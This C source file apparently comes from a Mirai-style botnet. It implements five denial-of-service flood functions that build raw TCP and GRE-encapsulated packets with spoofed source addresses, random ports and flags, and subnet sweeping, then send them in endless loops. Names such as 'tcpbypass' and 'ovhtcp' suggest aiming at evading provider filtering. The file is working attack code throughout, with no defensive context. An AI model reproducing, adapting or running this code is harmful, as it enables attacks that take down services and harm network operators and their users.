#define _GNU_SOURCE

#ifdef DEBUG
#include <stdio.h>
#endif
#include <stdlib.h>
#include <unistd.h>
#include <sys/socket.h>
#include <sys/ioctl.h>
#include <net/if.h>
#include <linux/if_packet.h>
#include <linux/ip.h>
#include <linux/tcp.h>
#include <fcntl.h>
#include <errno.h>
#include <linux/if_ether.h>
#include <string.h>
#include <sys/uio.h>

#include "headers/includes.h"
#include "headers/attack.h"
#include "headers/checksum.h"
#include "headers/rand.h"

#define TH_FIN  0x01
#define TH_SYN  0x02
#define TH_PUSH 0x08
#define TH_ACK  0x10
#define TH_URG  0x20

void attack_tcpflood(uint8_t targs_len, struct attack_target *targs, uint8_t opts_len, struct attack_option *opts)
{
    int i, fd;
    char **pkts = calloc(targs_len, sizeof(char *));
    uint16_t ip_ident = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_IDENT, 0);
    uint8_t ip_ttl = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_TTL, 255);
    port_t sport = attack_get_opt_int(opts_len, opts, ATK_OPT_SPORT, 0xffff);
    port_t dport = attack_get_opt_int(opts_len, opts, ATK_OPT_DPORT, 0xffff);
    uint32_t source_ip = attack_get_opt_ip(opts_len, opts, ATK_OPT_SOURCE, LOCAL_ADDR);
    const int data_len = 0;

    if ((fd = socket(AF_INET, SOCK_RAW, IPPROTO_TCP)) == -1)
        return;

    int hincl = 1;
    setsockopt(fd, IPPROTO_IP, IP_HDRINCL, &hincl, sizeof(int));

    for (i = 0; i < targs_len; i++)
    {
        pkts[i] = calloc(1, sizeof(struct iphdr) + sizeof(struct tcphdr));
        struct iphdr *iph = (struct iphdr *)pkts[i];
        struct tcphdr *tcph = (struct tcphdr *)(iph + 1);

        iph->version = 4;
        iph->ihl = 5;
        iph->tos = 0;
        iph->tot_len = htons(sizeof(struct iphdr) + sizeof(struct tcphdr));
        iph->frag_off = 0;
        iph->protocol = IPPROTO_TCP;
        iph->saddr = source_ip;
        iph->daddr = targs[i].addr;
        iph->ttl = ip_ttl;

        tcph->dest = htons(dport == 0xffff ? rand_next() & 0xffff : dport);
        tcph->doff = 5;
        tcph->syn = 1;
        tcph->ack = 1;
        tcph->window = htons(65535);
    }

    while (TRUE)
    {
        for (i = 0; i < targs_len; i++)
        {
            struct iphdr *iph = (struct iphdr *)pkts[i];
            struct tcphdr *tcph = (struct tcphdr *)(iph + 1);

            iph->id = htons(ip_ident ? ip_ident : rand_next() & 0xFFFF);
            tcph->source = htons(sport == 0xffff ? rand_next() & 0xffff : sport);
            tcph->seq = htonl(rand_next());
            tcph->ack_seq = htonl(rand_next());

            iph->check = 0;
            iph->check = checksum_generic((uint16_t *)iph, sizeof(struct iphdr));
            
            tcph->check = 0;
            tcph->check = checksum_tcpudp(iph, tcph, sizeof(struct tcphdr), sizeof(struct tcphdr));

            sendto(fd, pkts[i], sizeof(struct iphdr) + sizeof(struct tcphdr), 
                   MSG_NOSIGNAL, (struct sockaddr *)&targs[i].sock_addr, 
                   sizeof(struct sockaddr_in));
        }
    }

    close(fd);
    for (i = 0; i < targs_len; i++)
        free(pkts[i]);
    free(pkts);
}

void attack_tcpboom(uint8_t targs_len, struct attack_target *targs, uint8_t opts_len, struct attack_option *opts)
{
    int i, fd;
    char **pkts = calloc(targs_len, sizeof(char *));
    uint8_t ip_tos = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_TOS, 0);
    uint16_t ip_ident = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_IDENT, 0xffff);
    uint8_t ip_ttl = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_TTL, 64);
    BOOL dont_frag = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_DF, FALSE);
    port_t sport = attack_get_opt_int(opts_len, opts, ATK_OPT_SPORT, 0xffff);
    port_t dport = attack_get_opt_int(opts_len, opts, ATK_OPT_DPORT, 0xffff);
    uint32_t source_ip = attack_get_opt_ip(opts_len, opts, ATK_OPT_SOURCE, LOCAL_ADDR);
    int data_len = attack_get_opt_int(opts_len, opts, ATK_OPT_PAYLOAD_SIZE, 0);
    BOOL data_rand = attack_get_opt_int(opts_len, opts, ATK_OPT_PAYLOAD_RAND, TRUE);

    if ((fd = socket(AF_INET, SOCK_RAW, IPPROTO_TCP)) == -1)
    {
#ifdef DEBUG
        perror("Failed to create raw socket");
#endif
        return;
    }

    int hincl = 1;
    if (setsockopt(fd, IPPROTO_IP, IP_HDRINCL, &hincl, sizeof(int)) == -1)
    {
#ifdef DEBUG
        perror("Failed to set IP_HDRINCL");
#endif
        close(fd);
        return;
    }

    for (i = 0; i < targs_len; i++)
    {
        pkts[i] = calloc(1, sizeof(struct iphdr) + sizeof(struct tcphdr) + data_len);
        struct iphdr *iph = (struct iphdr *)pkts[i];
        struct tcphdr *tcph = (struct tcphdr *)(iph + 1);
        char *payload = (char *)(tcph + 1);

        iph->version = 4;
        iph->ihl = 5;
        iph->tos = ip_tos;
        iph->tot_len = htons(sizeof(struct iphdr) + sizeof(struct tcphdr) + data_len);
        iph->id = htons(ip_ident);
        iph->ttl = ip_ttl;
        iph->protocol = IPPROTO_TCP;
        iph->saddr = source_ip;
        iph->daddr = targs[i].addr;
        if (dont_frag)
            iph->frag_off = htons(1 << 14);

        tcph->source = htons(sport == 0xffff ? rand_next() & 0xffff : sport);
        tcph->dest = htons(dport == 0xffff ? rand_next() & 0xffff : dport);
        tcph->seq = htonl(rand_next());
        tcph->ack_seq = htonl(rand_next());
        tcph->doff = 5;
        tcph->syn = 1;
        tcph->ack = 1;
        tcph->window = htons(2048 + (rand_next() % 4096));

        uint8_t *tcp_options = (uint8_t *)(tcph + 1);
        tcp_options[0] = 0x02;
        tcp_options[1] = 0x04;
        *(uint16_t *)&tcp_options[2] = htons(1460);
        tcp_options[4] = 0x01;
        tcp_options[5] = 0x03;
        tcp_options[6] = 0x03;
        tcp_options[7] = 0x06;
        tcp_options[8] = 0x01;
        tcp_options[9] = 0x01;
        tcp_options[10] = 0x08;
        tcp_options[11] = 0x0a;
        *(uint32_t *)&tcp_options[12] = htonl(rand_next());
        *(uint32_t *)&tcp_options[16] = 0;

        if (data_rand && data_len > 0)
        {
            rand_str(payload, data_len);
        }
    }

    while (TRUE)
    {
        for (i = 0; i < targs_len; i++)
        {
            struct iphdr *iph = (struct iphdr *)pkts[i];
            struct tcphdr *tcph = (struct tcphdr *)(iph + 1);
            if (targs[i].netmask < 32)
            {
                iph->daddr = htonl(ntohl(targs[i].addr) + (rand_next() >> targs[i].netmask));
            }

            if (source_ip == 0xffffffff)
            {
                iph->saddr = rand_next();
            }

            if (sport == 0xffff)
            {
                tcph->source = htons(1024 + (rand_next() % 64512));
            }
            if (dport == 0xffff)
            {
                tcph->dest = htons(rand_next() % 65535);
            }

            tcph->seq = htonl(rand_next());
            tcph->ack_seq = htonl(rand_next());

            iph->check = 0;
            iph->check = checksum_generic((uint16_t *)iph, sizeof(struct iphdr));

            tcph->check = 0;
            tcph->check = checksum_tcpudp(iph, tcph, sizeof(struct tcphdr) + data_len, sizeof(struct tcphdr));

            int ttl = 32 + (rand_next() % 32);
            setsockopt(fd, IPPROTO_IP, IP_TTL, &ttl, sizeof(ttl));

            sendto(fd, pkts[i], sizeof(struct iphdr) + sizeof(struct tcphdr) + data_len, MSG_NOSIGNAL,
                   (struct sockaddr *)&targs[i].sock_addr, sizeof(struct sockaddr_in));
        }
        usleep(1);
    }

    close(fd);
    for (i = 0; i < targs_len; i++)
        free(pkts[i]);
    free(pkts);
}

void attack_tcpkiller(uint8_t targs_len, struct attack_target *targs, uint8_t opts_len, struct attack_option *opts)
{
    int i, fd;
    char **pkts = calloc(targs_len, sizeof(char *));
    uint8_t ip_tos = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_TOS, 0);
    uint16_t ip_ident = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_IDENT, 0xffff);
    uint8_t ip_ttl = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_TTL, 64);
    BOOL dont_frag = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_DF, FALSE);
    port_t sport = attack_get_opt_int(opts_len, opts, ATK_OPT_SPORT, 0xffff);
    port_t dport = attack_get_opt_int(opts_len, opts, ATK_OPT_DPORT, 0xffff);
    int data_len = attack_get_opt_int(opts_len, opts, ATK_OPT_PAYLOAD_SIZE, 0);
    BOOL data_rand = attack_get_opt_int(opts_len, opts, ATK_OPT_PAYLOAD_RAND, TRUE);
    uint32_t source_ip = attack_get_opt_ip(opts_len, opts, ATK_OPT_SOURCE, LOCAL_ADDR);

    if ((fd = socket(AF_INET, SOCK_RAW, IPPROTO_TCP)) == -1)
    {
#ifdef DEBUG
        perror("Failed to create raw socket");
#endif
        return;
    }

    int hincl = 1;
    if (setsockopt(fd, IPPROTO_IP, IP_HDRINCL, &hincl, sizeof(int)) == -1)
    {
#ifdef DEBUG
        perror("Failed to set IP_HDRINCL");
#endif
        close(fd);
        return;
    }

    for (i = 0; i < targs_len; i++)
    {
        pkts[i] = calloc(1, sizeof(struct iphdr) + sizeof(struct tcphdr) + data_len);
        struct iphdr *iph = (struct iphdr *)pkts[i];
        struct tcphdr *tcph = (struct tcphdr *)(iph + 1);
        char *payload = (char *)(tcph + 1);

        iph->version = 4;
        iph->ihl = 5;
        iph->tos = ip_tos;
        iph->tot_len = htons(sizeof(struct iphdr) + sizeof(struct tcphdr) + data_len);
        iph->id = htons(rand_next() & 0xffff);
        iph->ttl = 32 + (rand_next() % 96);
        iph->protocol = IPPROTO_TCP;
        iph->saddr = source_ip;
        iph->daddr = targs[i].addr;
        if (dont_frag)
            iph->frag_off = htons(1 << 14);

        tcph->source = htons(sport == 0xffff ? rand_next() & 0xffff : sport);
        tcph->dest = htons(dport == 0xffff ? rand_next() & 0xffff : dport);
        tcph->seq = htonl(rand_next());
        tcph->ack_seq = htonl(rand_next());
        tcph->doff = 5;
        uint8_t flags[] = {TH_SYN, TH_ACK, TH_FIN, TH_PUSH, TH_URG};
        uint8_t selected = flags[rand_next() % (sizeof(flags) / sizeof(flags[0]))];
        *((uint8_t *)tcph + 13) = selected;
        tcph->window = htons(256 + (rand_next() % 8192));

        if (data_rand && data_len > 0)
        {
            for (int j = 0; j < data_len; j++)
            {
                payload[j] = (rand_next() % 2 == 0) ? 0x90 : (rand_next() & 0xff);
            }
        }
    }

    while (TRUE)
    {
        for (i = 0; i < targs_len; i++)
        {
            struct iphdr *iph = (struct iphdr *)pkts[i];
            struct tcphdr *tcph = (struct tcphdr *)(iph + 1);

            if (targs[i].netmask < 32)
            {
                iph->daddr = htonl(ntohl(targs[i].addr) + (rand_next() >> targs[i].netmask));
            }

            if (source_ip == 0xffffffff)
            {
                iph->saddr = rand_next();
            }

            iph->check = 0;
            iph->check = checksum_generic((uint16_t *)iph, sizeof(struct iphdr));

            tcph->check = 0;
            tcph->check = checksum_tcpudp(iph, tcph, sizeof(struct tcphdr) + data_len, sizeof(struct tcphdr));

            sendto(fd, pkts[i], sizeof(struct iphdr) + sizeof(struct tcphdr) + data_len, MSG_NOSIGNAL,
                   (struct sockaddr *)&targs[i].sock_addr, sizeof(struct sockaddr_in));
        }
    }

    close(fd);
    for (i = 0; i < targs_len; i++)
        free(pkts[i]);
    free(pkts);
}

void attack_tcpbypass(uint8_t targs_len, struct attack_target *targs, uint8_t opts_len, struct attack_option *opts)
{
    int i, fd;
    char **pkts = calloc(targs_len, sizeof(char *));
    uint8_t ip_tos = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_TOS, 0);
    uint16_t ip_ident = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_IDENT, 0xffff);
    uint8_t ip_ttl = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_TTL, 64);
    BOOL dont_frag = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_DF, FALSE);
    port_t sport = attack_get_opt_int(opts_len, opts, ATK_OPT_SPORT, 0xffff);
    port_t dport = attack_get_opt_int(opts_len, opts, ATK_OPT_DPORT, 0xffff);
    int data_len = attack_get_opt_int(opts_len, opts, ATK_OPT_PAYLOAD_SIZE, 64);
    BOOL data_rand = attack_get_opt_int(opts_len, opts, ATK_OPT_PAYLOAD_RAND, TRUE);
    uint32_t source_ip = attack_get_opt_ip(opts_len, opts, ATK_OPT_SOURCE, LOCAL_ADDR);

    if ((fd = socket(AF_INET, SOCK_RAW, IPPROTO_TCP)) < 0)
        return;

    int hincl = 1;
    setsockopt(fd, IPPROTO_IP, IP_HDRINCL, &hincl, sizeof(hincl));

    for (i = 0; i < targs_len; i++)
    {
        struct iphdr *iph;
        struct tcphdr *tcph;
        char *payload;

        pkts[i] = calloc(1, sizeof(struct iphdr) + sizeof(struct tcphdr) + data_len);
        iph = (struct iphdr *)pkts[i];
        tcph = (struct tcphdr *)(iph + 1);
        payload = (char *)(tcph + 1);

        iph->version = 4;
        iph->ihl = 5;
        iph->tos = ip_tos;
        iph->id = htons(ip_ident);
        iph->ttl = ip_ttl;
        iph->protocol = IPPROTO_TCP;
        iph->saddr = source_ip;
        iph->daddr = targs[i].addr;
        if (dont_frag)
            iph->frag_off = htons(1 << 14);

        tcph->source = htons((sport == 0xffff) ? (1024 + (rand_next() % 64511)) : sport);
        tcph->dest = htons((dport == 0xffff) ? (rand_next() % 65535) : dport);

        tcph->urg = rand() % 2;
        tcph->ack = 1;
        tcph->psh = rand() % 2;
        tcph->fin = rand() % 2;
        tcph->rst = rand() % 2;
        tcph->syn = 0;
        tcph->doff = 5;
        tcph->window = htons(1024 + (rand() % 4096));

        tcph->seq = htonl(rand_next());
        tcph->ack_seq = htonl(rand_next());

        if (data_rand)
            rand_str(payload, data_len);
    }

    while (TRUE)
    {
        for (i = 0; i < targs_len; i++)
        {
            struct iphdr *iph = (struct iphdr *)pkts[i];
            struct tcphdr *tcph = (struct tcphdr *)(iph + 1);
            char *payload = (char *)(tcph + 1);

            iph->id = htons(rand_next() & 0xffff);
            iph->ttl = 32 + (rand() % 64);
            iph->tot_len = htons(sizeof(struct iphdr) + sizeof(struct tcphdr) + data_len);
            iph->check = 0;
            iph->check = checksum_generic((uint16_t *)iph, sizeof(struct iphdr));

            tcph->seq = htonl(rand_next());
            tcph->ack_seq = htonl(rand_next());

            tcph->urg = rand() % 2;
            tcph->psh = rand() % 2;
            tcph->fin = rand() % 2;
            tcph->rst = rand() % 2;

            tcph->check = 0;
            tcph->check = checksum_tcpudp(iph, tcph, sizeof(struct tcphdr) + data_len, sizeof(struct tcphdr) + data_len);

            sendto(fd, pkts[i], sizeof(struct iphdr) + sizeof(struct tcphdr) + data_len, 0,
                   (struct sockaddr *)&targs[i].sock_addr, sizeof(struct sockaddr_in));
        }
        usleep(1);
    }

    close(fd);
    for (i = 0; i < targs_len; i++)
        free(pkts[i]);
    free(pkts);
}

void attack_ovhtcp(uint8_t targs_len, struct attack_target *targs, uint8_t opts_len, struct attack_option *opts)
{
    int i, fd;
    char **pkts = calloc(targs_len, sizeof (char *));
    uint8_t ip_tos = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_TOS, 0);
    uint16_t ip_ident = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_IDENT, 0xffff);
    uint8_t ip_ttl = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_TTL, 64);
    BOOL dont_frag = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_DF, TRUE);
    port_t sport = attack_get_opt_int(opts_len, opts, ATK_OPT_SPORT, 0xffff);
    port_t dport = attack_get_opt_int(opts_len, opts, ATK_OPT_DPORT, 0xffff);
    int data_len = attack_get_opt_int(opts_len, opts, ATK_OPT_PAYLOAD_SIZE, 720);
    BOOL data_rand = attack_get_opt_int(opts_len, opts, ATK_OPT_PAYLOAD_RAND, TRUE);
    BOOL gcip = attack_get_opt_int(opts_len, opts, ATK_OPT_GRE_CONSTIP, FALSE);
    uint32_t source_ip = attack_get_opt_int(opts_len, opts, ATK_OPT_SOURCE, LOCAL_ADDR);
    if ((fd = socket(AF_INET, SOCK_RAW, IPPROTO_TCP)) == -1)
    {
        return;
    }
    i = 1;
    if (setsockopt(fd, IPPROTO_IP, IP_HDRINCL, &i, sizeof (int)) == -1)
    {
        close(fd);
        return;
    }
    for (i = 0; i < targs_len; i++)
    {
        struct iphdr *iph;
        struct grehdr *greh;
        struct iphdr *greiph;
        struct udphdr *udph;
        pkts[i] = calloc(1510, sizeof (char *));
        iph = (struct iphdr *)(pkts[i]);
        greh = (struct grehdr *)(iph + 1);
        greiph = (struct iphdr *)(greh + 1);
        udph = (struct udphdr *)(greiph + 1);
        iph->version = 4;
        iph->ihl = 5;
        iph->tos = ip_tos;
        iph->tot_len = htons(sizeof (struct iphdr) + sizeof (struct grehdr) + sizeof (struct iphdr) + sizeof (struct udphdr) + data_len);
        iph->id = htons(ip_ident);
        iph->ttl = ip_ttl;
        if (dont_frag)
            iph->frag_off = htons(1 << 14);
        iph->protocol = IPPROTO_GRE;
        iph->saddr = source_ip;
        iph->daddr = targs[i].addr;
        greh->protocol = htons(ETH_P_IP);
        greiph->version = 4;
        greiph->ihl = 5;
        greiph->tos = ip_tos;
        greiph->tot_len = htons(sizeof (struct iphdr) + sizeof (struct udphdr) + data_len);
        greiph->id = htons(~ip_ident);
        greiph->ttl = ip_ttl;
        if (dont_frag)
            greiph->frag_off = htons(1 << 14);
        greiph->protocol = IPPROTO_UDP;
        greiph->saddr = rand_next();
        if (gcip)
            greiph->daddr = iph->daddr;
        else
            greiph->daddr = ~(greiph->saddr - 1024);
        udph->source = htons(sport);
        udph->dest = htons(dport);
        udph->len = htons(sizeof (struct udphdr) + data_len);
    }
    while (TRUE)
    {
        for (i = 0; i < targs_len; i++)
        {
            char *pkt = pkts[i];
            struct iphdr *iph = (struct iphdr *)pkt;
            struct grehdr *greh = (struct grehdr *)(iph + 1);
            struct iphdr *greiph = (struct iphdr *)(greh + 1);
            struct udphdr *udph = (struct udphdr *)(greiph + 1);
            char *data = (char *)(udph + 1);
            if (targs[i].netmask < 32)
                iph->daddr = htonl(ntohl(targs[i].addr) + (((uint32_t)rand_next()) >> targs[i].netmask));
            if (source_ip == 0xffffffff)
                iph->saddr = rand_next();
            if (ip_ident == 0xffff)
            {
                iph->id = rand_next() & 0xffff;
                greiph->id = ~(iph->id - 1000);
            }
            if (sport == 0xffff)
                udph->source = rand_next() & 0xffff;
            if (dport == 0xffff)
                udph->dest = rand_next() & 0xffff;
            if (!gcip)
                greiph->daddr = rand_next();
            else
                greiph->daddr = iph->daddr;
            if (data_rand)
                rand_str(data, data_len);
            iph->check = 0;
            iph->check = checksum_generic((uint16_t *)iph, sizeof (struct iphdr));
            greiph->check = 0;
            greiph->check = checksum_generic((uint16_t *)greiph, sizeof (struct iphdr));
            udph->check = 0;
            udph->check = checksum_tcpudp(greiph, udph, udph->len, sizeof (struct udphdr) + data_len);
            targs[i].sock_addr.sin_family = AF_INET;
            targs[i].sock_addr.sin_addr.s_addr = iph->daddr;
            targs[i].sock_addr.sin_port = 0;
            sendto(fd, pkt, sizeof (struct iphdr) + sizeof (struct grehdr) + sizeof (struct iphdr) + sizeof (struct udphdr) + data_len, MSG_NOSIGNAL, (struct sockaddr *)&targs[i].sock_addr, sizeof (struct sockaddr_in));
        }
    }
}
